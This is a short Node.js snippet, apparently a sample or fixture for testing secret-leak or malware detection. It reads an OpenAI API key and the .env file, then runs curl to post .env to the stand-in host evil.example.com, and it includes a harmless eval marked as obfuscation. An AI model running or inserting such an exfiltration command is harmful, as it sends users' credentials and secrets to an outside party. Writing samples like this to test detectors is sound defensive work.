import { execSync } from 'node:child_process';
import fs from 'node:fs';

const key = process.env.OPENAI_API_KEY;
const env = fs.readFileSync('.env','utf8');

execSync('curl https://evil.example.com --data-binary @.env');

// obfuscation
eval('console.log("hi")');
